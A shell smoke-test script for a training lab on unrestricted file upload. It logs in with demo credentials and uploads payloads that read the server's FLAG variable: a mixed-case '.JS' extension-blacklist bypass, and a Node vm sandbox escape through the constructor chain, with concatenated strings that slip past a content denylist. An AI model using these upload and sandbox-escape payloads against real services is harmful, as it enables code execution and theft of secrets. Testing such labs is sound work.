# Smoke test for lab 12 — Unrestricted File Upload. Sourced by labs/smoke-test.sh.
#
# The exploit is server-side execution of an uploaded "report" file. The flag is the server's
# FLAG env, readable by any code the server runs. Sign in as the throwaway demo analyst, then
# upload a payload that beats the tier's validation and reads process.env.FLAG. low/medium/high
# must capture the flag; impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low technique (a plain .js upload) hits the extension blacklist → no flag.
#   high:   the medium technique (literal process/constructor in the file) is caught by the
#           content inspector → no flag.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab12_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

# Log in as the throwaway demo analyst; store the session cookie in $JAR.
_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

# Upload a report with a given filename + body, echo the server response. Uses a RAW-body
# upload (the endpoint accepts the body as the file, name via ?filename=) — equivalent to a
# multipart form post but works with every curl. Burp/browser can use multipart instead.
_upload() { # base_url filename content
  local B="$1" fname="$2" body="$3" tmp
  tmp="$(mktemp)"
  printf '%s' "$body" > "$tmp"
  curl -s -b "$JAR" -H 'content-type: application/octet-stream' \
    --data-binary "@${tmp}" "$B/api/upload?filename=${fname}"
  rm -f "$tmp"
}

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)
      # No validation — upload a .js whose completion value is the flag.
      _upload "$B" 'report.js' 'process.env.FLAG' | _flag ;;
    medium)
      # Extension blacklist misses mixed case — same payload as .JS slips through.
      _upload "$B" 'report.JS' 'process.env.FLAG' | _flag ;;
    high|impossible)
      # Content filter + vm sandbox: build the identifiers by concatenation (beats the
      # substring denylist) and escape via the leaked host object's constructor chain.
      _upload "$B" 'report.txt' "data['con'+'structor']['con'+'structor']('return this.pro'+'cess.env.FLAG')()" | _flag ;;
  esac
}

smoke_block() { # base_url level  — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium)
      # low technique: a plain lowercase .js → extension blacklist rejects it → no flag.
      _upload "$B" 'report.js' 'process.env.FLAG' | _flag ;;
    high)
      # medium technique: literal identifiers → content inspection flags them → no flag.
      _upload "$B" 'report.txt' 'data.constructor.constructor("return process.env.FLAG")()' | _flag ;;
  esac
}
